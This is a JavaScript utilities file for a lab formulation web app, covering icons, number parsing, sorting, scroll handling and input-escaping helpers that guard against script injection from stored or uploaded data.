// ============================================================
// HELPERS / UTILS
// ============================================================

var flMsg = typeof flMsg === 'function' ? flMsg : function flMsg(key, vars, fallback) {
  if (!key) return fallback || '';
  try {
    const rt = typeof window !== 'undefined' ? window.FL_I18N : null;
    if (rt && typeof rt.flMsg === 'function') return rt.flMsg(key, vars, fallback);
  } catch (_) { /* fall through */ }
  return fallback || '';
};
// ---- Icon library --------------------------------------------------
// Black PNG glyphs from icns/. The .svg-icon CSS class (preserved from
// the prior inline-SVG iteration) sets size + vertical alignment to
// match the existing .dl-icon / .print-icon / .search-icon pattern.
//
// To use: place `${ICON.edit}` (etc.) inside button HTML.
//
// Note: PNGs are intentionally dark-on-transparent — they sit on the
// white-ish button backgrounds used in both light and dark mode here.
// If button surfaces ever go dark, add a CSS filter:invert(1) rule
// under the dark-mode parent.
const ICON = {
  // Pencil over a square — universally read as "edit".
  edit:     '<img class="svg-icon" src="icns-svg/actions/edit.svg?v=a518740d86" alt="" aria-hidden="true">',
  // Two stacked rectangles — copy / duplicate.
  dup:      '<img class="svg-icon" src="icns-svg/actions/duplicate.svg?v=dcbf5dcc5c" alt="" aria-hidden="true">',
  // Square with arrow out the top-right — "open in detail" / view.
  open:     '<img class="svg-icon" src="icns-svg/actions/open.svg?v=b20b833c6f" alt="" aria-hidden="true">',
  // X / cross — delete. svg-icon (14px) so a "✕ Delete" button lines up with the
  // edit/duplicate icon buttons (the fl-cross glyph renders a touch shorter).
  cross:    '<img class="svg-icon" src="icns-svg/actions/cross.svg?v=531369453c" alt="" aria-hidden="true">',
  // Plus / "+" — create. Used on the icon-only blue square primary CTAs in each
  // view's top bar (Add Ingredient, New Formula, …). Black artwork; the
  // .btn-primary.btn-icon-only rule in CSS flips it white on the blue square.
  add:      '<img class="svg-icon" src="icns-svg/actions/add.svg?v=d4e567093c" alt="" aria-hidden="true">',
  // Three black bars — chart / analytics. Black bar-graph.svg artwork; on
  // dark surfaces callers add filter:brightness(0)invert(1) to flip it white.
  barChart: '<img class="svg-icon" src="icns-svg/menu-bar/bar-graph.svg?v=6af1b5797f" alt="" aria-hidden="true">',
  // Arrow into a tray — upload / import ("data flowing INTO the app").
  // Use on buttons that ingest data from the user: Import JSON, Import
  // Prices CSV, Upload SDS, Load Demo Dataset.
  upload:   '<img class="svg-icon" src="icns-svg/actions/import.svg?v=6ecba9920d" alt="" aria-hidden="true">',
  // Export / save-to-disk icon. Use on buttons that hand data off
  // as a file: Export JSON, CSV download, PNG save, PDF save, etc.
  export:   '<img class="svg-icon" src="icns-svg/actions/export.svg?v=a571b71cd4" alt="" aria-hidden="true">',
  // Paperclip — attachments. Inline so it inherits text color (monochrome,
  // dark-mode-aware), replacing the colored 📎 emoji in section headers.
  paperclip: '<svg class="svg-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true" style="width:16px;height:16px;vertical-align:-3px"><path d="M21.44 11.05l-9.19 9.19a6 6 0 0 1-8.49-8.49l9.19-9.19a4 4 0 0 1 5.66 5.66l-9.2 9.19a2 2 0 0 1-2.83-2.83l8.49-8.48"/></svg>',
  // Barcode — label printing / scan. Filled vertical bars, monochrome.
  barcode: '<svg class="svg-icon" viewBox="0 0 24 24" aria-hidden="true" style="vertical-align:-3px"><g fill="currentColor"><rect x="3" y="5" width="1.6" height="14"/><rect x="6" y="5" width="1" height="14"/><rect x="8.4" y="5" width="2" height="14"/><rect x="11.6" y="5" width="1" height="14"/><rect x="14" y="5" width="1.6" height="14"/><rect x="17" y="5" width="1" height="14"/><rect x="19.4" y="5" width="1.6" height="14"/></g></svg>',
  // Two opposing curved arrows — sync / refresh / two-way data flow.
  // Used on the ERP sync button so it visually parallels the import/
  // export buttons (same 14px box, same vertical-align) instead of the
  // font-glyph ⇅ which renders at a different size + weight.
  sync:    '<svg class="svg-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true" style="vertical-align:-3px"><polyline points="23 4 23 10 17 10"/><polyline points="1 20 1 14 7 14"/><path d="M3.51 9a9 9 0 0 1 14.85-3.36L23 10M1 14l4.64 4.36A9 9 0 0 0 20.49 15"/></svg>',
  // Benzene ring — molecule / structure / chemistry actions. Used on
  // both Compute InChIKeys and Substructure since both are RDKit-driven
  // operations; the button label differentiates them.
  molecule: '<svg class="svg-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true" style="vertical-align:-3px"><polygon points="12 3 20 7.5 20 16.5 12 21 4 16.5 4 7.5"/><circle cx="12" cy="12" r="3"/></svg>',
  // Funnel — filter toggle. Monochrome, inherits text color (so it tints blue
  // when the filter row is open). Used icon-only on the Ingredients toolbar.
  funnel:  '<svg class="svg-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true" style="vertical-align:-3px"><polygon points="22 3 2 3 10 12.46 10 19 14 21 14 12.46 22 3"/></svg>',
};

// The count after a tab's name, one style everywhere (Jun, 22 Oct: "some are pills, some have ()"): "Versions (2)",
// "History (4)", "Usage (12)", "Formulas (0)". null (a tab with nothing to count) shows nothing. Warnings on a tab
// (an expired document, a regulatory concern) stay coloured badges: they flag a problem, they don't count the contents.
function flTabCount(n) { return n == null ? '' : ` (${n})`; }
// The picker's "move the selection to another level" row, shared by Compare Results and Stability (Jun, 3 Nov: "make
// the button pretty and subtle"): ↑ to the broader levels the picks belong to, ↓ to the finer ones under them, each
// with its count. up / down: [{ label, count, onclick, title }]. '' when there's nowhere to go.
function flGrainRowHtml(up, down) {
  // No tooltip (Jun, 3 Nov): the label and count say it; the title stays for screen readers only.
  // A level with nothing to move to stays in the row, greyed (52b): the row never appears, grows or shrinks under the
  // pointer as picks change, so the list below it doesn't jump between clicks.
  const chip = (g, dir) => g.count ? `<button type="button" class="fl-grain-chip" onclick="${g.onclick}" aria-label="${esc(g.title || g.label)}">${esc(g.label)} <span class="fl-grain-n">${g.count}</span></button>`
    : `<button type="button" class="fl-grain-chip" disabled aria-label="${esc(g.label)}: ${flMsg('ui.util.pick_first', null, "pick something first")}">${esc(g.label)} <span class="fl-grain-n">0</span></button>`;
  const part = (list, dir, word) => list && list.length
    ? `<span class="fl-grain-part fl-grain-${dir}"><span class="fl-grain-word"><span class="fl-ar fl-ar-${dir === 'up' ? 'n' : 's'}" aria-hidden="true"></span>${word}</span>${list.map(g => chip(g, dir)).join('')}</span>` : '';
  const html = part(up, 'up', flMsg('ui.util.roll_up', null, "Roll up")) + part(down, 'down', flMsg('ui.util.drill_down', null, "Drill down"));
  return html ? `<div class="fl-grain" role="group" aria-label="${flMsg('ui.util.move_selection_level', null, "Move the selection to another level")}">${html}</div>` : '';
}

// A name cut in the middle when it doesn't fit (52b): "Brightening…Serum #12", not "Brightening Serum #…". Demo
// and real names often differ only at the end (#3, rep 2, v4), so the end is what must stay. The tail is the last
// words up to `max` characters; it never shrinks, and the head takes the ellipsis. An ID with no spaces splits after
// its last - _ . or / instead (SAMP-QCS-…0001A, 52c). Neither: the usual end cut. Fits by width (CSS .fl-mid).
function flMidNameHtml(label, max) {
  const s = String(label == null ? '' : label).trim(), lim = max || 10;
  let cut = -1, sep = -1;
  for (let i = s.length - 1; i > 0; i--) {
    if (s.length - i - 1 > lim) break;
    if (s[i] === ' ') cut = i;
    else if (/[-_./]/.test(s[i]) && i < s.length - 1) sep = i;
  }
  if (cut > 0) return `<span class="fl-mid"><span class="fl-mid-a">${esc(s.slice(0, cut))}</span><span class="fl-mid-b">${esc(s.slice(cut + 1))}</span></span>`;
  if (sep > 0) return `<span class="fl-mid"><span class="fl-mid-a">${esc(s.slice(0, sep + 1))}</span><span class="fl-mid-b fl-mid-tight">${esc(s.slice(sep + 1))}</span></span>`;
  return `<span class="fl-mid"><span class="fl-mid-a">${esc(s)}</span></span>`;
}

// A file someone else uploaded, ready to open on our origin. A blob: URL inherits the page's origin, and Storage hands
// back whatever type the uploader claimed, so HTML or SVG would run as us (security review, 5 Nov 2026). Only types a
// browser shows without running anything keep their type; the rest become a plain download.
const FL_INERT_TYPES = new Set(['application/pdf', 'image/png', 'image/jpeg', 'image/gif', 'image/webp', 'image/bmp', 'image/avif', 'text/plain', 'text/csv']);
function flInertBlob(blob) {
  if (!blob) return blob;
  const t = String(blob.type || '').split(';')[0].trim().toLowerCase();
  return FL_INERT_TYPES.has(t) && t === blob.type ? blob : new Blob([blob], { type: FL_INERT_TYPES.has(t) ? t : 'application/octet-stream' });
}

function esc(s) {
  if (s == null) return '';
  return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;');
}

// A typed or pasted number with commas, as plain digits: "8,500" → "8500", "8,5" → "8.5", "1.234,5" → "1234.5". Anything
// that isn't a number comes back as typed. Only d,ddd could be either; it follows the person's locale, or `decimal` when
// the rest of a paste settles it (round 14: a viscosity typed as "8,500" saved and showed as 8.00 cP).
function flNumText(raw, decimal) {
  const t = String(raw == null ? '' : raw).trim();
  if (!t.includes(',') || !/^[-+]?[\d.,]+(e[-+]?\d+)?$/i.test(t)) return t;
  const m = /^([-+]?)([\d.,]+)(.*)$/.exec(t), n = m[2];
  const out = s => m[1] + s + m[3];
  if (/^\d{1,3}(,\d{3})+\.\d*$/.test(n) || /^\d{1,3}(,\d{3}){2,}$/.test(n)) return out(n.replace(/,/g, ''));
  if (/^\d{1,3}(\.\d{3})+,\d*$/.test(n)) return out(n.replace(/\./g, '').replace(',', '.'));
  if (/^[1-9]\d{0,2},\d{3}$/.test(n)) {
    if (decimal == null) { try { decimal = (new Intl.NumberFormat().formatToParts(1.5).find(x => x.type === 'decimal') || {}).value === ','; } catch (_) { decimal = false; } }
    return out(n.replace(',', decimal ? '.' : ''));
  }
  return /^\d*,\d+$/.test(n) ? out(n.replace(',', '.')) : t;
}

// Several readings typed or pasted into one value ("8.9, 9.4, 9.1"): each as number text, or null when it is one value.
// 24 Dec: the box kept the whole text and every analysis read its first number. A comma or space that could be one
// number's own ("1,250", "1 000") is left alone; flReadingUnclear names the space case, which no code can settle.
function flSplitReadings(raw) {
  const t = String(raw == null ? '' : raw).trim();
  if (!t || flReadingUnclear(t)) return null;
  const parts = (/[;\n\t|]/.test(t) ? t.split(/[;\n\t|]+/) : /,\s/.test(t) ? t.split(/,\s+/) : /\s/.test(t) ? t.split(/\s+/)
    : /^[-+]?\d*,\d+$/.test(t) || flNumText(t) !== t ? [t] : t.split(',')).map(x => x.trim()).filter(Boolean);
  if (parts.length < 2 || !parts.every(p => /^[-+]?(\d+([.,]\d+)*|[.,]\d+)(e[-+]?\d+)?$/i.test(p))) return null;
  const out = parts.map(p => flNumText(p));
  return out.every(p => Number.isFinite(Number(p))) ? out : null;
}
// "850 900": one number with a space in it, or two readings.
function flReadingUnclear(raw) { return /^[-+]?\d{1,3}( \d{3})+([.,]\d+)?$/.test(String(raw == null ? '' : raw).trim().replace(/[\u00a0\u2009\u202f]/g, ' ')); }

// Encode a value for a '…'-quoted JS string inside a "…"-quoted inline handler:
// onclick="fn('${escJsAttr(v)}')". A bare .replace(/'/g, "\\'") is not enough:
// a trailing backslash in the text turns \' into \\' and closes the string,
// and without esc() an &#39; decodes back to ' before the handler parses.
function escJsAttr(v) {
  return esc(String(v == null ? '' : v)
    .replace(/\\/g, '\\\\').replace(/'/g, "\\'")
    .replace(/\n/g, '\\n').replace(/\r/g, '\\r')
    .replace(/\u2028/g, '\\u2028').replace(/\u2029/g, '\\u2029'));
}

// Record ids go into inline handlers raw, hundreds of times ('${f.id}'). That
// is safe only because an id never holds a character that ends a '\u2026' string or
// a "\u2026" attribute: the app mints base36 / demo-\u2026 / _blend:\u2026 ids, and a typed
// UID is held to validateUid(). Synced rows, imported files and restored
// backups are someone else's bytes, so every way in runs them through here:
// a record whose own id is unsafe is dropped, an unsafe reference (\u2026Id / \u2026Ids)
// is removed (no safe record can match it), a nested id is re-minted, and a
// uid loses the unsafe characters. Everything else about an id is allowed \u2014
// spaces included \u2014 so nothing legitimate is ever touched.
const FL_ID_UNSAFE = /['"`\\<>&\u0000-\u001f\u007f\u2028\u2029]/;
function flIdUnsafe(v) { return typeof v === 'string' && FL_ID_UNSAFE.test(v); }
const _FL_REF_KEY = /^[a-z][A-Za-z0-9]*Ids?$/;
// Security review, 5 Nov 2026: row data is free-form, so a member writing directly to the API can put anything in a
// field the form only ever fills with a number, a date or a short unit, and those were rendered unescaped. Rendering now
// escapes them; this also takes the markup out on the way in, so a missed site or a stored row can't carry it.
// QA sweep 7 Nov: also targetQuantity / actualQuantity and the number-only ingredient fields (mw, density).
// QA 17 Nov: a step's and a step preset's duration, temperature and rpm (numbers in the form, anything in a stored row).
const _FL_PLAIN_KEY = /^(unit|amount|quantity|qty|date|status|mw|density|duration|temperature|rpm)$|(Unit|Date|At|Quantity|Qty)$/;
const FL_PLAIN_UNSAFE = /[<>"`\\\u0000-\u001f\u007f\u2028\u2029]/g;
// Lists of rows the pages walk without asking whether a row is there. A null among a formula's steps took the formula
// page and its batches' pages down (QA, 17 Nov), so an empty slot is taken out on the way in.
const _FL_ROW_LIST_KEY = /^(steps|composition|measurements|customFields|conditions|factorValues|theoreticalParameters|calibrations)$/;
function _flScrubIdFields(o, depth, tally) {
  if (!o || typeof o !== 'object' || depth > 12) return;
  if (Array.isArray(o)) { o.forEach(x => _flScrubIdFields(x, depth + 1, tally)); return; }
  Object.keys(o).forEach(k => {
    const v = o[k];
    if (k === 'id') {
      if (flIdUnsafe(v)) { o[k] = uid(); tally.fixed++; }
    } else if (k === 'uid') {
      if (flIdUnsafe(v)) { const s = v.replace(new RegExp(FL_ID_UNSAFE.source, 'g'), ''); if (s) o[k] = s; else delete o[k]; tally.fixed++; }
    } else if (_FL_REF_KEY.test(k)) {
      if (flIdUnsafe(v)) { delete o[k]; tally.fixed++; return; }
      if (Array.isArray(v) && v.some(flIdUnsafe)) { o[k] = v.filter(x => !flIdUnsafe(x)); tally.fixed++; }
    } else if (typeof v === 'string' && _FL_PLAIN_KEY.test(k) && v.search(FL_PLAIN_UNSAFE) >= 0) {
      o[k] = v.replace(FL_PLAIN_UNSAFE, ''); tally.fixed++;
    }
    if (Array.isArray(v) && _FL_ROW_LIST_KEY.test(k) && v.some(x => x == null)) { o[k] = v.filter(x => x != null); tally.fixed++; }
    if (v && typeof v === 'object') _flScrubIdFields(o[k], depth + 1, tally);
  });
}
// One record, in place. false = its own id is unsafe; the caller drops it.
function flScrubRecordIds(rec, tally) {
  tally = tally || { dropped: 0, fixed: 0 };
  if (!rec || typeof rec !== 'object') return true;
  if (flIdUnsafe(rec.id)) { tally.dropped++; return false; }
  _flScrubIdFields(rec, 0, tally);   // its own id already passed, so only the rest can change
  return true;
}
// A list of records, in place (the same array comes back, filtered).
function flScrubRecordList(list, tally) {
  if (!Array.isArray(list)) return list;
  let w = 0;
  for (let r = 0; r < list.length; r++) if (flScrubRecordIds(list[r], tally)) list[w++] = list[r];
  list.length = w;
  return list;
}
// Every collection in a whole dataset (load, import, restore). Returns the tally.
function flScrubDbIds(d) {
  const tally = { dropped: 0, fixed: 0 };
  if (!d || typeof d !== 'object') return tally;
  Object.keys(d).forEach(k => {
    if (Array.isArray(d[k])) flScrubRecordList(d[k], tally);
    else if (d[k] && typeof d[k] === 'object') _flScrubIdFields(d[k], 0, tally);
  });
  if (tally.dropped || tally.fixed) console.warn(`[TTLab] unsafe ids: dropped ${tally.dropped} record(s), repaired ${tally.fixed} field(s)`);
  return tally;
}

// Rebuilding a container's innerHTML resets every scroll area inside it (and a
// shrink-then-grow resets the container's own). Snapshot the scrolled elements
// by their position in the tree and return a restore() to call after the
// rebuild; it is safe to call more than once (e.g. again after a chart mounts).
function flScrollSnapshot(root) {
  if (!root) return () => {};
  const path = el => { const out = []; while (el && el !== root) { out.unshift([...el.parentNode.children].indexOf(el)); el = el.parentNode; } return out; };
  const saved = [root, ...root.querySelectorAll('*')].filter(e => e.scrollTop || e.scrollLeft)
    .map(e => ({ id: e === root ? '' : (e.id || ''), path: e === root ? [] : path(e), top: e.scrollTop, left: e.scrollLeft }));
  return () => saved.forEach(({ id, path: p, top, left }) => {
    // Prefer the id. The child-index path is only valid while the rebuilt
    // markup has the SAME SHAPE, and a repaint that collapses a section changes
    // it: Compare's controls block is two children expanded and one collapsed,
    // which shifted every later index by one, so toggling it wrote the picker's
    // offset onto the wrong element and the list jumped to the top (measured
    // 2026-09-20). Ids in this app are unique, so no containment check — after
    // `root.outerHTML = …` the captured root is detached anyway, and callers
    // pass a surviving ancestor for exactly that reason.
    let el = id ? document.getElementById(id) : null;
    if (!el) { el = root; for (const i of p) { el = el && el.children[i]; } }
    if (el) { el.scrollTop = top; el.scrollLeft = left; }
  });
}

// Keep the item the user just clicked (or, when a click moves that item, a
// neighbour of it) at the same spot on screen through a redraw that rebuilds it
// (36e). A picker that re-renders on every tick lost its
// place: Find by Results' scope menus jumped back to the top, and Formulas →
// Analyze → Compare threw the ticked chip 700–900 px off screen. Measures the
// item before, runs redraw(), finds it again with refind(), then scrolls its
// scrollable ancestors (innermost first, then the window) by the drift. Also
// absorbs rows that appear above it (a "✕ Clear" row after the first tick).
function flKeepClickedInPlace(anchorEl, refind, redraw) {
  const y0 = (anchorEl && anchorEl.isConnected) ? anchorEl.getBoundingClientRect().top : null;
  redraw();
  if (y0 == null) return;
  const fix = () => {
    const el = refind && refind();
    if (!el || !el.isConnected) return;
    let dy = el.getBoundingClientRect().top - y0;
    for (let e = el.parentElement; e && Math.abs(dy) >= 1; e = e.parentElement) {
      if (e.scrollHeight <= e.clientHeight + 1) continue;
      const oy = getComputedStyle(e).overflowY;
      if (!/(auto|scroll)/.test(oy) && e !== document.scrollingElement) continue;
      const before = e.scrollTop;
      e.scrollTop = before + dy;
      dy -= (e.scrollTop - before);
    }
    if (Math.abs(dy) >= 1) window.scrollBy(0, dy);
  };
  fix();
  // A chart or late layout below can still shift it once the frame settles.
  if (typeof requestAnimationFrame === 'function') requestAnimationFrame(fix);
}

// ── KPI strips fold (build 37u) ────────────────────────────────────────────
// The count tiles at the top of the Dashboard, Inventory and Documents took
// 180-340 px on a phone before the page's actual content (Jun, 2026-09-29).
// Each strip now sits under a one-line "Overview" header that folds it away.
// Folded, the header still reads the numbers, warnings first ("6 low stock ·
// 5 expiring ≤30d · …"), so nothing that needs attention disappears.
// Remembered per strip and device; with no choice made yet, phones start
// folded and wider screens open. A strip with an active tile filter always
// renders open, so the filter that shapes the list is never hidden.
//   items: [{ label, n, tone }]  tone 'red' | 'amber' marks a warning
const _FL_KPI_FOLD_KEY = 'formlab_kpi_fold_';
function _flKpiFolded(key) {
  let v = null;
  try { v = localStorage.getItem(_FL_KPI_FOLD_KEY + key); } catch (_) {}
  if (v === '1') return true;
  if (v === '0') return false;
  return typeof window !== 'undefined' && window.innerWidth < 768;
}
function flKpiFoldHtml(key, bodyHtml, items, opts) {
  opts = opts || {};
  const folded = !opts.forceOpen && _flKpiFolded(key);
  const esc_ = (x) => String(x == null ? '' : x).replace(/[&<>"]/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));
  const list = (items || []).filter(it => it && it.label);
  const warn = it => (it.tone === 'red' || it.tone === 'amber') && +it.n > 0;
  const ordered = list.filter(warn).concat(list.filter(it => !warn(it)));
  // "Missing SDS" → "missing SDS": lower-case ordinary words only, so SDS /
  // CoA stay as written.
  const lower = (t) => String(t).replace(/\b([A-Z])([a-z]+)\b/g, (w, a, b) => a.toLowerCase() + b);
  const sum = ordered.map(it => `<span class="fl-kpi-sum-item${warn(it) ? ' ' + it.tone : ''}">${esc_(it.n)} ${esc_(lower(it.label))}</span>`)
    .join('<span class="fl-kpi-sum-sep" aria-hidden="true">·</span>');
  return `<div class="fl-kpi-fold${folded ? ' collapsed' : ''}" data-kpi-fold="${esc_(key)}">
    <button type="button" class="fl-kpi-fold-h" aria-expanded="${folded ? 'false' : 'true'}" onclick="flKpiFoldToggle(this)" title="${folded ? flMsg('ui.util.show_overview', null, "Show the overview") : flMsg('ui.appscr.fold_overview', null, "Fold the overview")}" aria-label="${folded ? flMsg('ui.util.show_overview', null, "Show the overview") : flMsg('ui.appscr.fold_overview', null, "Fold the overview")}">
      <span class="fl-kpi-fold-caret" aria-hidden="true"><span class="fl-tri fl-tri-down"></span></span>
      <span class="fl-kpi-fold-title">${esc_(opts.title || flMsg('ui.rpt.sec_overview', null, "Overview"))}</span>
      <span class="fl-kpi-fold-sum">${sum}</span>
    </button>
    <div class="fl-kpi-fold-body">${bodyHtml}</div>
  </div>`;
}
// The strip's own row is its toggle (Jun, 12 Dec: "Overview as a button is a waste of space" → "Row is the toggle"):
// folded, the one-line summary; open, a small "▾ OVERVIEW" over the tiles. No top-bar button, no round corner button.
function flKpiFoldToggle(btn) {
  const w = btn && (btn.classList && btn.classList.contains('fl-kpi-fold') ? btn : btn.closest('.fl-kpi-fold'));
  if (!w) return;
  const folded = w.classList.toggle('collapsed');
  const h = w.querySelector('.fl-kpi-fold-h');
  if (h) { h.setAttribute('aria-expanded', folded ? 'false' : 'true'); h.title = folded ? (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.attr.title.6ff0731f13", { defaultValue: "Show the overview" }) : ('Show the overview')) : (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.attr.title.cdac4a5434", { defaultValue: "Fold the overview" }) : ('Fold the overview')); h.setAttribute('aria-label', h.title); }
  try { localStorage.setItem(_FL_KPI_FOLD_KEY + w.getAttribute('data-kpi-fold'), folded ? '1' : '0'); } catch (_) {}   // sync-exempt: a per-device view preference
}

// ── Steady view on expand / collapse (build 37o) ──────────────────────────
// Clicking a section header must leave that header where it was on screen.
// Two things used to move it:
//  - collapsing near the bottom of a scrolled form (New Formula → Details):
//    the scroll position had to shrink, so everything above slid DOWN instead
//    of the content below coming up (Jun, 2026-09-29);
//  - toggles that redraw the whole page (Stability, Compare Results, the Test
//    Reports dashboard, the Stock Movements card) can land at another scroll.
// One capture listener notes the header's screen position before the click
// runs, then scrolls it back. When the page can't scroll that far, a spacer
// at the bottom of the scroll area makes room; it shrinks away as soon as it
// scrolls out of view below, so it never leaves a blank screen behind.
const _FL_STEADY_SEL = '.fl-fold-h, .data-fold-head, .ing-section-h, summary, [aria-expanded], [data-steady]';
const _FL_STEADY_FN = /^\s*(flToggleFold|toggleIngFormSection|_stabToggleCollapse|_vizToggleCollapse|_testCompareToggle\w*Collapsed|_taToggleFiltersCollapsed|_stockMovToggleCard|trToggleMeasExpand|toggleUsedIn|toggleIngDetail|_asmDoeToggleOpen|toggleTestDashboard|toggleFormulaAnalysis|toggleMoreAcc)\(/;
function _flSteadyTarget(t) {
  if (!t || !t.closest) return null;
  const el = t.closest(_FL_STEADY_SEL + ', [onclick]');
  if (!el || el.disabled) return null;
  if (el.matches(_FL_STEADY_SEL)) return el;
  return _FL_STEADY_FN.test(el.getAttribute('onclick') || '') ? el : null;
}
// Find the header again: the same node, or its replacement after a redraw.
function _flSteadyRefind(el, loc) {
  if (el.isConnected) return el;
  if (loc.id) return document.getElementById(loc.id);
  if (loc.onclick) {
    const all = [...document.querySelectorAll('[onclick]')].filter(x => x.getAttribute('onclick') === loc.onclick);
    return all[loc.idx] || all[0] || null;
  }
  return null;
}
function _flScrollerOf(el) {
  for (let e = el.parentElement; e && e !== document.body; e = e.parentElement) {
    const oy = getComputedStyle(e).overflowY;
    if (/(auto|scroll)/.test(oy)) return e;
  }
  return document.scrollingElement || document.documentElement;
}
function _flSteadyFix(el, loc, y0) {
  const cur = _flSteadyRefind(el, loc);
  if (!cur || !cur.isConnected) return;
  let dy = cur.getBoundingClientRect().top - y0;
  if (Math.abs(dy) < 1) return;
  const sc = _flScrollerOf(cur);
  const isDoc = sc === document.scrollingElement || sc === document.documentElement;
  const before = isDoc ? window.scrollY : sc.scrollTop;
  if (isDoc) window.scrollBy(0, dy); else sc.scrollTop = before + dy;
  dy -= (isDoc ? window.scrollY : sc.scrollTop) - before;
  if (dy < 1) return;
  // Couldn't scroll far enough (the content above got shorter at the bottom
  // of the page): make room below, then scroll the rest.
  const host = isDoc ? (document.getElementById('content') || document.body) : sc;
  let sp = host.querySelector(':scope > .fl-steady-spacer');
  if (!sp) { sp = document.createElement('div'); sp.className = 'fl-steady-spacer'; sp.setAttribute('aria-hidden', 'true'); }
  host.appendChild(sp);   // always last
  sp.style.height = ((parseFloat(sp.style.height) || 0) + dy) + 'px';
  if (isDoc) window.scrollBy(0, dy); else sc.scrollTop += dy;
  _flSteadyWatch(sc, isDoc, sp);
}
// Shrink the spacer to the part still on screen; it only ever sits below
// everything, so shrinking the hidden part moves nothing.
function _flSteadyWatch(sc, isDoc, sp) {
  if (sp._flWatched) return;
  sp._flWatched = true;
  const target = isDoc ? window : sc;
  const trim = () => {
    if (!sp.isConnected) { target.removeEventListener('scroll', trim); return; }
    const bottom = isDoc ? window.innerHeight : sc.getBoundingClientRect().bottom;
    const visible = Math.max(0, bottom - sp.getBoundingClientRect().top);
    const h = parseFloat(sp.style.height) || 0;
    if (visible < h) sp.style.height = visible + 'px';
    if (visible <= 0) { sp.remove(); target.removeEventListener('scroll', trim); }
  };
  target.addEventListener('scroll', trim, { passive: true });
}
(function _flSteadyInstall() {
  if (typeof document === 'undefined') return;
  document.addEventListener('click', (e) => {
    if (e.button !== 0 || e.metaKey || e.ctrlKey || e.shiftKey) return;
    const el = _flSteadyTarget(e.target);
    if (!el) return;
    const y0 = el.getBoundingClientRect().top;
    // Only a header you can see (a scripted click on one scrolled away would
    // otherwise leave a screen of spacer behind).
    if (y0 < 0 || y0 > window.innerHeight) return;
    const oc = el.getAttribute('onclick');
    const loc = { id: el.id || null, onclick: oc,
      idx: oc ? [...document.querySelectorAll('[onclick]')].filter(x => x.getAttribute('onclick') === oc).indexOf(el) : 0 };
    const run = () => {
      _flSteadyFix(el, loc, y0);
      // A field the toggle focused (a fold opens on its first box) stays visible.
      const a = document.activeElement;
      if (a && a !== document.body && a !== el && !el.contains(a) && a.scrollIntoView) {
        const r = a.getBoundingClientRect();
        if (r.bottom > window.innerHeight || r.top < 0) a.scrollIntoView({ block: 'nearest' });
      }
    };
    setTimeout(run, 0);
    if (typeof requestAnimationFrame === 'function') requestAnimationFrame(() => requestAnimationFrame(run));
    setTimeout(run, 160);   // late redraws (charts) settle
  }, true);
})();

// Stored text (audit summaries, stock notes) written before 2026-09-16 can hold
// the arrow icon markup from the old icon sweep; show it as a plain arrow.
const _FL_AR_TEXT = { e: '→', w: '←', ne: '↗', se: '↘', n: '↑', s: '↓' };
function flArrowText(s) {
  if (s == null) return '';
  return String(s).replace(/<span class="fl-ar fl-ar-(\w+)"><\/span>/g, (_, d) => _FL_AR_TEXT[d] || '→');
}

// ============================================================
// LABEL ORDER — one comparator for every chip row, filter dropdown and picker
// ------------------------------------------------------------
// Alphabetical the way a person reads a list: case- and accent-insensitive, and
// runs of digits compared as numbers so "Batch 2" sits before "Batch 10" rather
// than after it. Lists of NAMED records (formulas, ingredients, projects, test
// panels) sort through this. Lists of records that ARE a point in time (batches,
// samples, reports) stay newest-first instead — the same split DEFAULT_SORT in
// js/sorting.js already makes for the tables, so a chip row and the table it
// filters never disagree about order.
//
// Enumerations are the third case and sort through NEITHER: Draft · Active ·
// Approved reads as a lifecycle, and High · Medium · Low as a scale, so those
// keep their declared order with any custom values appended alphabetically.
function flByLabel(a, b) { return flNatCmp(a, b); }
// A to Z with numbers as numbers, decimals too: 0.5%, 1%, 1.5%, 2%. The browser's own numeric order reads 1.5 as 1, a
// dot, 5, and puts 1.5% before 1% (24 Dec). "v1.10" and "1.2.3" are versions, compared part by part as before.
function flNatCmp(a, b) {
  const s = v => String(v == null ? '' : v), o = { numeric: true, sensitivity: 'base' };
  const k = v => /\d\.\d/.test(v) ? v.replace(/(?<![vV.\d])(\d+)(?:\.(\d+))?(?![\d.]*\d)/g, (_, i, f) => i + (f || '').slice(0, 6).padEnd(6, '0')) : null;
  const x = s(a), y = s(b), kx = k(x), ky = k(y);
  if (kx != null || ky != null) {
    const all = v => v.replace(/(?<![vV.\d])(\d+)(?:\.(\d+))?(?![\d.]*\d)/g, (_, i, f) => i + (f || '').slice(0, 6).padEnd(6, '0'));
    const c = all(x).localeCompare(all(y), undefined, o);
    if (c) return c;
  }
  return x.localeCompare(y, undefined, o);
}

// Sort items by the text they will DISPLAY, not by the id behind it — a chip row
// built from `[...new Set(ids)]` is otherwise in record order, which reads as no
// order at all once a workspace has more than a handful of records.
function flSortByLabel(items, label) {
  const f = (typeof label === 'function') ? label : (x => x && x[label || 'name']);
  return (items || []).slice().sort((x, y) => flByLabel(f(x), f(y)));
}

// People lists (Jun, 17 Oct): A–Z by the name shown (`nameOf`: the display name, else the email),
// the flByLabel rule. `pins` are tests for who goes first, in order (you, active now, the owner);
// each group is A–Z. Used by every list of workspace members, so the same people read the same way.
function flSortPeople(list, nameOf, pins) {
  const ps = pins || [];
  const rank = p => { const i = ps.findIndex(t => t(p)); return i < 0 ? ps.length : i; };
  return (list || []).slice().sort((a, b) => (rank(a) - rank(b)) || flByLabel(nameOf(a), nameOf(b)));
}

// Team roles in the order People shows them, as the Roles and seats key does (Jun, 19 Oct): who runs the lab,
// who writes, who reads. Plural names head each group.
const FL_TEAM_ROLE_ORDER = ['team_lab_manager', 'team_formulator', 'team_technician', 'team_qa_reviewer', 'team_viewer', 'team_auditor', 'team_it_admin'];
